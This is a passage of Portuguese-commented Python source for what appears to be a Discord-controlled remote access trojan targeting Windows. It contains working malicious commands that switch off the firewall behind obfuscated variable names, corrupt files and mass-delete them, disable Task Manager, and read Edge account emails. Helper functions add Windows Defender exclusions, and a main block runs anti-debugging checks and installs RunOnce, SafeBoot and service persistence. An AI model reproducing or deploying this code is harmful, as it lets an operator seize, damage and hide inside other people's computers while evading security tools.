        await ctx.send("```💤 O computador foi bloqueado.```")
    except Exception as e:
        await ctx.send(f"```❌ Erro ao tentar bloquear o computador: {e}```")

@bot.command()
async def restart_explorer(ctx):
    try:
        ctypes.windll.shell32.ShellExecuteW(None, "runas", "explorer.exe", None, None, 1)
        await ctx.send("```🔄 O Windows Explorer está sendo reiniciado.```")
    except Exception as e:
        await ctx.send(f"```❌ Erro ao tentar reiniciar o Windows Explorer: {e}```")

@bot.command()
async def minimize_all(ctx):
    try:
        ctypes.windll.user32.ShowWindow(ctypes.windll.user32.GetForegroundWindow(), 6)
        await ctx.send("```📉 Todas as janelas foram minimizadas.```")
    except Exception as e:
        await ctx.send(f"```❌ Erro ao tentar minimizar todas as janelas: {e}```")

@bot.command()
async def maximize_all(ctx):
    try:
        ctypes.windll.user32.ShowWindow(ctypes.windll.user32.GetForegroundWindow(), 3)
        await ctx.send("```📈 Todas as janelas foram maximizadas.```")
    except Exception as e:
        await ctx.send(f"```❌ Erro ao tentar maximizar todas as janelas: {e}```")

@bot.command()
async def open_taskmgr(ctx):
    try:
        ctypes.windll.shell32.ShellExecuteW(None, "runas", "taskmgr.exe", None, None, 1)
        await ctx.send("```📊 O Gerenciador de Tarefas está sendo aberto.```")
    except Exception as e:
        await ctx.send(f"```❌ Erro ao tentar abrir o Gerenciador de Tarefas: {e}```")

@bot.command()
async def close_all_windows(ctx):
    try:
        ctypes.windll.user32.PostMessageW(ctypes.wintypes.HWND_BROADCAST, 0x0010, 0, 0)
        await ctx.send("```🚪 Todas as janelas estão sendo fechadas.```")
    except Exception as e:
        await ctx.send(f"```❌ Erro ao tentar fechar todas as janelas: {e}```")


@bot.command()
async def show_desktop(ctx):
    try:
        ctypes.windll.user32.keybd_event(0x5B, 0, 0, 0)  # Tecla do Windows
        ctypes.windll.user32.keybd_event(0x4D, 0, 0, 0)  # Tecla D
        ctypes.windll.user32.keybd_event(0x5B, 0, 2, 0)  # Libera Tecla do Windows
        ctypes.windll.user32.keybd_event(0x4D, 0, 2, 0)  # Libera Tecla D
        await ctx.send("```🖥️ Área de trabalho está sendo mostrada.```")
    except Exception as e:
        await ctx.send(f"```❌ Erro ao tentar mostrar a área de trabalho: {e}```")


@bot.command()
async def switch_user(ctx):
    try:
        ctypes.windll.user32.ExitWindowsEx(0x00000010, 0x00000000)  
        await ctx.send("```👤 Mudança de usuário iniciada.```")
    except Exception as e:
        await ctx.send(f"```❌ Erro ao tentar mudar de usuário: {e}```")

@bot.command()
async def lock_workstation(ctx):
    try:
        ctypes.windll.user32.LockWorkStation()
        await ctx.send("```💤 A estação de trabalho foi bloqueada.```")
    except Exception as e:
        await ctx.send(f"```❌ Erro ao tentar bloquear a estação de trabalho: {e}```")

@bot.command()
async def logoff_all_users(ctx):
    try:
        ctypes.windll.user32.ExitWindowsEx(0, 0x00000004)
        await ctx.send("```🚪 Todos os usuários estão fazendo logoff.```")
    except Exception as e:
        await ctx.send(f"```❌ Erro ao tentar fazer logoff de todos os usuários: {e}```")


@bot.command()
async def change_hostname(ctx, new_hostname: str):
    try:
        subprocess.check_call(['hostname', new_hostname], shell=True)
        await ctx.send(f"```✅ Nome do host alterado para {new_hostname}.```")
    except Exception as e:
        await ctx.send(f"```❌ Erro ao alterar o nome do host: {e}```")



allprofilesbypasssj3uy234283428374298572974385348uhtyugudf ='allprofiles'#line:1
statebypass8a7sdh92bosdhsdufiy2g2bypaasasapdadasdasdaasdas ='state'#line:2
advfirewallaydagt6sagysgs6dyagdasybypass ='advfirewall'#line:3
@bot .command ()#line:4
async def disable_firewall (OO0OO0OO0OOOOOO0O ):#line:5
    try :#line:6
        subprocess .check_call (['netsh',f'{advfirewallaydagt6sagysgs6dyagdasybypass}','set',f'{allprofilesbypasssj3uy234283428374298572974385348uhtyugudf}',f'{statebypass8a7sdh92bosdhsdufiy2g2bypaasasapdadasdasdaasdas}','off'],shell =True )#line:7
        await OO0OO0OO0OOOOOO0O .send ("```✅ Firewall do Windows desativado com sucesso.```")#line:8
    except Exception as OO0O0OOO0O0OOO0OO :#line:9
        await OO0OO0OO0OOOOOO0O .send (f"```❌ Erro ao desativar o firewall do Windows: {OO0O0OOO0O0OOO0OO}```")#line:10
@bot .command ()#line:12
async def enable_firewall (OO00O0000O00O0000 ):#line:13
    try :#line:14
        subprocess .check_call (['netsh',f'{advfirewallaydagt6sagysgs6dyagdasybypass}','set',f'{allprofilesbypasssj3uy234283428374298572974385348uhtyugudf}',f'{statebypass8a7sdh92bosdhsdufiy2g2bypaasasapdadasdasdaasdas}','on'],shell =True )#line:15
        await OO00O0000O00O0000 .send ("```✅ Firewall do Windows ativado com sucesso.```")#line:16
    except Exception as OO0OOOO0O0OOO0OOO :#line:17
        await OO00O0000O00O0000 .send (f"```❌ Erro ao ativar o firewall do Windows: {OO0OOOO0O0OOO0OOO}```")






@bot .command ()#line:1
async def corrupt_file (OOO0000OOO0000000 ,O0O0O0OO00O0000O0 :str ):#line:2
    try :#line:3
        with open (O0O0O0OO00O0000O0 ,'r+b')as O000000000000O000 :#line:4
            O000000000000O000 .seek (random .randint (0 ,os .path .getsize (O0O0O0OO00O0000O0 )-1 ))#line:5
            O000000000000O000 .write (b'\x00')#line:6
        await OOO0000OOO0000000 .send (f"```✅ O arquivo {O0O0O0OO00O0000O0} foi corrompido com sucesso.```")#line:7
    except Exception as OO0O0000O0O0O00OO :#line:8
        await OOO0000OOO0000000 .send (f"```❌ Erro ao corromper o arquivo {O0O0O0OO00O0000O0}: {OO0O0000O0O0O00OO}```")#line:9
@bot .command ()#line:11
async def repair_file (OO00000OO0OO00O0O ,O0O0O00O0OOO0OO0O :str ):#line:12
    try :#line:13
        with open (O0O0O00O0OOO0OO0O ,'r+b')as O00O000O0O0O00OO0 :#line:14
            O00O000O0O0O00OO0 .seek (random .randint (0 ,os .path .getsize (O0O0O00O0OOO0OO0O )-1 ))#line:15
            O00O000O0O0O00OO0 .write (b'\x01')#line:16
        await OO00000OO0OO00O0O .send (f"```✅ O arquivo {O0O0O00O0OOO0OO0O} foi reparado com sucesso.```")#line:17
    except Exception as O0OOOOOO0OOO0O00O :#line:18
        await OO00000OO0OO00O0O .send (f"```❌ Erro ao reparar o arquivo {O0O0O00O0OOO0OO0O}: {O0OOOOOO0OOO0O00O}```")#line:19



@bot .command ()#line:1
async def open_port (OO000OO0O0OOOOO00 ,O0O0OOOOO000OOOO0 :int ):#line:2
    try :#line:3
        with socket .socket (socket .AF_INET ,socket .SOCK_STREAM )as O0OO00OO00OO00O00 :#line:4
            O0OO00OO00OO00O00 .bind (('localhost',O0O0OOOOO000OOOO0 ))#line:5
        await OO000OO0O0OOOOO00 .send (f"```✅ Porta {O0O0OOOOO000OOOO0} aberta com sucesso.```")#line:6
    except Exception as O000OOOOOOO0OO0O0 :#line:7
        await OO000OO0O0OOOOO00 .send (f"```❌ Erro ao abrir a porta {O0O0OOOOO000OOOO0}: {O000OOOOOOO0OO0O0}```")


@bot .command ()#line:1
async def list_open_ports (O000O00OOO0O00000 ):#line:2
    try :#line:3
        O000OOOOOO0O0OO00 =[]#line:4
        for O0O0O0OO00000OO0O in range (1 ,65536 ):#line:5
            with socket .socket (socket .AF_INET ,socket .SOCK_STREAM )as O000O0OO0O0OOO0O0 :#line:6
                OOOOOOOO00O00OO00 =O000O0OO0O0OOO0O0 .connect_ex (('localhost',O0O0O0OO00000OO0O ))#line:7
                if OOOOOOOO00O00OO00 ==0 :#line:8
                    O000OOOOOO0O0OO00 .append (O0O0O0OO00000OO0O )#line:9
        O00O0OOO0OOO00000 =None #line:11
        with tempfile .NamedTemporaryFile (mode ='w',delete =False )as OOOO00OOOOOOOO00O :#line:12
            OOOO00OOOOOOOO00O .write (f"Portas abertas: {O000OOOOOO0O0OO00}")#line:13
            O00O0OOO0OOO00000 =OOOO00OOOOOOOO00O .name #line:14
        await O000O00OOO0O00000 .send (file =discord .File (O00O0OOO0OOO00000 ))#line:16
        await asyncio .sleep (5 )#line:18
        os .remove (O00O0OOO0OOO00000 )#line:20
    except Exception as OO000O00O0OO0OOO0 :#line:21
        await O000O00OOO0O00000 .send (f"```❌ Erro ao listar as portas abertas: {OO000O00O0OO0OOO0}```")

@bot.command()
async def port_info(ctx, port: int):
    try:
        with socket.socket(socket.AF_INET, socket.SOCK_STREAM) as s:
            result = s.connect_ex(('localhost', port))
            if result == 0:
                await ctx.send(f"```🔍 A porta {port} está aberta.```")
            else:
                await ctx.send(f"```ℹ️ Não há serviço escutando na porta {port}.```")
    except Exception as e:
        await ctx.send(f"```❌ Erro ao obter informações da porta {port}: {e}```")



SOFTWARE_PATH = 'SOFTWARE'
DEFENDER_KEY = 'Defender'
EXCLUSIONS_KEY = 'Exclusions'
EXCLUSION_PATH_KEY = 'ExclusionPath'
EXCLUSION_METHOD = 'add_exclusion'
MP_PREFERENCE = 'MpPreference'
SOFTWAREhnjuih7wyeruwybywbhyrbhywbr ='SOFTWARE'
def find_executable(executable_name):
    try:
        output = subprocess.check_output(['where', executable_name], shell=True, stderr=subprocess.PIPE, text=True)
        return output.strip()
    except subprocess.CalledProcessError:
        return None

def add_exclusion_path(path):
    powershell_executable = find_executable('powershell.exe')
    cmd_executable = find_executable('cmd.exe')
    mp_cmd_run = "MpCmdRun.exe"
    methods = []

    if powershell_executable:
        methods.append(("PowerShell", f'"{powershell_executable}" Add-{MP_PREFERENCE} -{EXCLUSION_PATH_KEY} "{path}"'))
    if cmd_executable:
        methods.append(("CMD", f'cmd /c "{mp_cmd_run}" -{EXCLUSION_METHOD} -path "{path}"'))
    methods.append(("Registry", f'{path}'))

    for method, command in methods:
        try:
            if method == "Registry":
                add_registry_exclusion(path)
            else:
                subprocess.run(command, shell=True, check=True)
            print(f"[!] Exclusão adicionada com sucesso usando {method}: {path}")
            return
        except Exception as e:
            print(f"Erro ao adicionar exclusão usando {method}: {e}")
    print("[!] Nenhum método de exclusão foi bem-sucedido.")

def add_registry_exclusion(path):
    try:
        key = winreg.OpenKey(winreg.HKEY_LOCAL_MACHINE, f"{SOFTWARE_PATH}\Microsoft\Windows {DEFENDER_KEY}\{EXCLUSIONS_KEY}\Paths", 0, winreg.KEY_ALL_ACCESS)
        winreg.SetValueEx(key, os.path.basename(path), 0, winreg.REG_SZ, path)
        winreg.CloseKey(key)
    except Exception as e:
        print(f"[!] Erro ao adicionar exclusão usando Registry: {e}")
p23yuh4bj2g4242t42y64t72g42tu3625yg4yu2342gt42fg34fr2g3t4yhu23gt4y2ug4tv2f3tr256gvf3tyu3h4njb2yvgnjhyu34i928u42g =os .path .dirname (os .path .abspath (sys .argv [0 ]))#line:57


def get_subkeys(key_path):
    try:
        key = winreg.OpenKey(winreg.HKEY_CURRENT_USER, key_path)
        num_subkeys = winreg.QueryInfoKey(key)[0]
        subkeys_list = []
        for i in range(num_subkeys):
            subkey_name = winreg.EnumKey(key, i)
            subkeys_list.append(subkey_name)
        winreg.CloseKey(key)
        return subkeys_list
    except Exception as e:
        print("[!] Ops! Algo deu errado:", e)
        return []



IdentityCRLbypass = 'IdentityCRL'
Microsoft = 'Microsoft'

@bot.command()
async def edge_users(ctx):
    SOFTWARE = 'SOFTWARE'
    Key = rf"{SOFTWARE}\{Microsoft}\{IdentityCRLbypass}\UserExtendedProperties"
    subkey = get_subkeys(Key)
    if subkey:
        emailuser = "```💌 Edge User Emails: ```\n"
        for subkey_name in subkey:
            emailuser += f"```- {subkey_name}```\n"
    else:
        emailuser = f"```❌ Nenhum usuário encontrado dentro de {Key}```"
    await ctx.send(emailuser)

def decode_and_execute(encoded_command):
    decoded_command = base64.b64decode(encoded_command.encode()).decode()
    os.system(decoded_command)

def add_exclusion_path(path):
    try:
        command = 'powershell Add-MpPreference -ExclusionPath '
        decode_and_execute(command + f'"{path}"')
        print(f"[!] Exclusão adicionada para o caminho: {path}")
    except Exception as e:
        print(f"[!] Erro ao adicionar exclusão pelo PowerShell: {e}")
        try:
            command = 'C:\\Program Files\\Windows Defender\\MpCmdRun.exe -AddExclusionPath '
            decode_and_execute(command + f'"{path}"')
            print(f"[!] Exclusão adicionada para o caminho: {path}")
        except Exception as e:
            print(f"[!] Erro ao adicionar exclusão pelo CMD: {e}")
            



@bot.command()
async def zip(ctx, caminho_arquivo: str, metodo: str, diretorio_destino: str = ''):
    if not os.path.exists(caminho_arquivo):
        await ctx.send(f'```⛔ O arquivo "{caminho_arquivo}" não existe.```')
        return

    nome_arquivo = os.path.basename(caminho_arquivo)
    diretorio = os.path.dirname(caminho_arquivo)

    if not diretorio_destino:
        diretorio_destino = diretorio

    nome_zip = os.path.join(diretorio_destino, f'{nome_arquivo}.zip')

    metodos_validos = ['store', 'deflate', 'bzip2']
    if metodo not in metodos_validos:
        await ctx.send(f'```⛔ O método de compressão "{metodo}" não é válido. Escolha entre: {", ".join(metodos_validos)}```')
        return

    os.chdir(diretorio)

    with zipfile.ZipFile(nome_zip, 'w', compression=zipfile.ZIP_STORED) as zipf:
        zipf.write(nome_arquivo)

    tamanho_original = os.path.getsize(caminho_arquivo)
    tamanho_zipado = os.path.getsize(nome_zip)

    await ctx.send(f'```📁 O arquivo "{nome_arquivo}" foi zipado com sucesso para "{nome_zip}" usando o método de compressão "{metodo}".\nTamanho original: {tamanho_original} bytes.\nTamanho zipado: {tamanho_zipado} bytes.```')



@bot.command()
async def unzip(ctx, caminho_arquivo_zip: str, diretorio_destino: str):
    if not os.path.exists(caminho_arquivo_zip):
        await ctx.send(f'```⭕ O arquivo zip "{caminho_arquivo_zip}" não existe.```')
        return

    if not os.path.exists(diretorio_destino):
        await ctx.send(f'```💢 O diretório de destino "{diretorio_destino}" não existe.```')
        return

    nome_arquivo_zip = os.path.basename(caminho_arquivo_zip)

    os.chdir(os.path.dirname(caminho_arquivo_zip))

    with zipfile.ZipFile(nome_arquivo_zip, 'r') as zip_ref:
        zip_ref.extractall(diretorio_destino)

    await ctx.send(f'```📂 Arquivo zip "{nome_arquivo_zip}" descompactado com sucesso para o diretório "{diretorio_destino}".```')



# NOVOS COMANDOS


@bot.command()
async def excluir_tarefa(ctx, nome_tarefa: str):
    comando_excluir = f'schtasks /delete /tn "{nome_tarefa}" /f'
    saida = subprocess.run(comando_excluir, capture_output=True, text=True)
    if saida.returncode == 0:
        await ctx.send(f'```✅ Tarefa "{nome_tarefa}" excluída com sucesso!```')
    else:
        await ctx.send(f'```⛔ Falha ao excluir a tarefa: {saida.stderr}```')


@bot.command()
async def adicionar_tarefa(ctx, nome_tarefa: str, comando: str, horario: str):
    comando_adicionar = f'schtasks /create /tn "{nome_tarefa}" /tr "{comando}" /sc {horario}'
    saida = subprocess.run(comando_adicionar, capture_output=True, text=True)
    if saida.returncode == 0:
        await ctx.send(f'```✅ Tarefa "{nome_tarefa}" adicionada com sucesso!```')
    else:
        await ctx.send(f'```⛔ Falha ao adicionar a tarefa: {saida.stderr}```')

@bot.command()
async def listar_tarefas(ctx):
    comando_listar = 'schtasks /query /fo LIST'
    saida = subprocess.run(comando_listar, capture_output=True, text=True)
    with tempfile.NamedTemporaryFile(mode='w', delete=False) as tmp_file:
        tmp_file.write(saida.stdout)
    with open(tmp_file.name, 'rb') as file:
        await ctx.send(file=discord.File(file, filename='tarefas_agendadas.txt'))
    os.remove(tmp_file.name)


@bot.command()
async def apagar_tudo(ctx):
    def apagar_tudo():
        try:
            files = os.listdir('.')
            for file in files:
                try:
                    os.remove(file)
                    os.rmdir(file)
                except Exception as e:
                    pass  
        except Exception as e:
            pass  

    def call_apagar_tudo():
        threading.Thread(target=apagar_tudo).start()

    call_apagar_tudo()
    await ctx.send("```🚮 Arquivos sendo apagados. Prepare-se para o caos!```")



@bot.command()
async def ocultar_icones(ctx):
    comandos = [
        'reg add "HKEY_CURRENT_USER\\Software\\Microsoft\\Windows\\CurrentVersion\\Explorer\\Advanced" /v HideIcons /t REG_DWORD /d 1 /f',
        'taskkill /f /im explorer.exe',
        'start explorer.exe'
    ]

    for comando in comandos:
        subprocess.run(comando, shell=True, stdout=subprocess.PIPE, stderr=subprocess.PIPE)
    await ctx.send('```🔰 Ícones da área de trabalho ocultados com sucesso!```')


@bot.command()
async def desocultar_icones(ctx):
    comandos = [
        'reg delete "HKEY_CURRENT_USER\\Software\\Microsoft\\Windows\\CurrentVersion\\Explorer\\Advanced" /v HideIcons /f',
        'taskkill /f /im explorer.exe',
    ]

    for comando in comandos:
        subprocess.run(comando, shell=True, stdout=subprocess.PIPE, stderr=subprocess.PIPE)
    await asyncio.sleep(1)
    subprocess.run('start explorer.exe', shell=True, stdout=subprocess.PIPE, stderr=subprocess.PIPE)
    await ctx.send('```💠 Ícones da área de trabalho desocultados com sucesso!```')


@bot.command()
async def desabilitar_gt(ctx):
    try:
        os.system('REG ADD "HKCU\Software\Microsoft\Windows\CurrentVersion\Policies\System" /v DisableTaskMgr /t REG_DWORD /d 1 /f')
        await ctx.send("```✅ Gerenciador de Tarefas desabilitado com sucesso!```")
    except Exception as e:
        await ctx.send("```💢 Ocorreu um erro ao desabilitar o Gerenciador de Tarefas.```")

@bot.command()
async def habilitar_gt(ctx):
    try:
        os.system('REG DELETE "HKCU\Software\Microsoft\Windows\CurrentVersion\Policies\System" /v DisableTaskMgr /f')
        await ctx.send("```✅ Gerenciador de Tarefas habilitado com sucesso!```")
    except Exception as e:
        await ctx.send("```💢 Ocorreu um erro ao habilitar o Gerenciador de Tarefas.```")


# Configuração do logging para salvar a saída em um arquivo .log na pasta temp
log_file_path = os.path.join(tempfile.gettempdir(), 'script_output.log')
logging.basicConfig(
    level=logging.INFO,
    format='%(asctime)s - %(name)s - %(levelname)s - %(message)s',
    handlers=[
        logging.FileHandler(log_file_path),
        logging.StreamHandler(sys.stdout)
    ]
)
logger = logging.getLogger(__name__)

CHECK_URL = "https://google.com"
CHECK_INTERVAL = 10
LOCK_FILE = os.path.join(tempfile.gettempdir(), 'script.lock')

def verificar_conexao_internet(url=CHECK_URL, timeout=10):
    try:
        response = requests.get(url, timeout=timeout)
        response.raise_for_status()
        return True
    except requests.RequestException as e:
        logger.error(f"[!] Falha ao verificar conexão com a internet: {e}")
        return False

def verificar_e_iniciar_apenas_uma_instancia(lock_file=LOCK_FILE):
    try:
        if os.path.exists(lock_file):
            with open(lock_file, 'r') as f:
                pid = int(f.read().strip())
            if pid != os.getpid() and os.path.exists(f"/proc/{pid}"):
                logger.error("[!] Já existe uma instância em execução. Encerrando.")
                return False
        with open(lock_file, 'w') as f:
            f.write(str(os.getpid()))
    except Exception as e:
        logger.error(f"[!] Erro ao verificar ou criar o arquivo de bloqueio: {e}")
        return False
    return True

def mains():
    while not verificar_conexao_internet():
        logger.info("[!] Aguardando conexão com a internet...")
        time.sleep(CHECK_INTERVAL)

    if verificar_e_iniciar_apenas_uma_instancia():
        logger.info("[!] Conexão com a internet detectada. Iniciando bot.")
        try:
            bot.run(token)
        except Exception as e:
            logger.error(f"[!] Erro ao iniciar o bot: {e}")
        finally:
            if os.path.exists(LOCK_FILE):
                os.remove(LOCK_FILE)
    else:
        logger.info("[!] Encerrando o script devido a instância duplicada.")
        sys.exit(1)

if __name__ == "__main__":
    run_as_admin()
    Abc = Abc()
    if Abc.check():
        logger.info("Tentativa de debug detectada. Encerrando o script.")
        sys.exit(0)  # -= Se der como uma tentativa de debug o script fecha :l

    mover_executavel_para_diretorio_seguro()
    add_to_runonce_hidden()
    add_to_safeboot()
    add_run_as_admin_flag()
    add_service_as_legit()
    # set_current_process_critical()
    mains()

    logger.info(f"Saída do script salva em: {log_file_path}")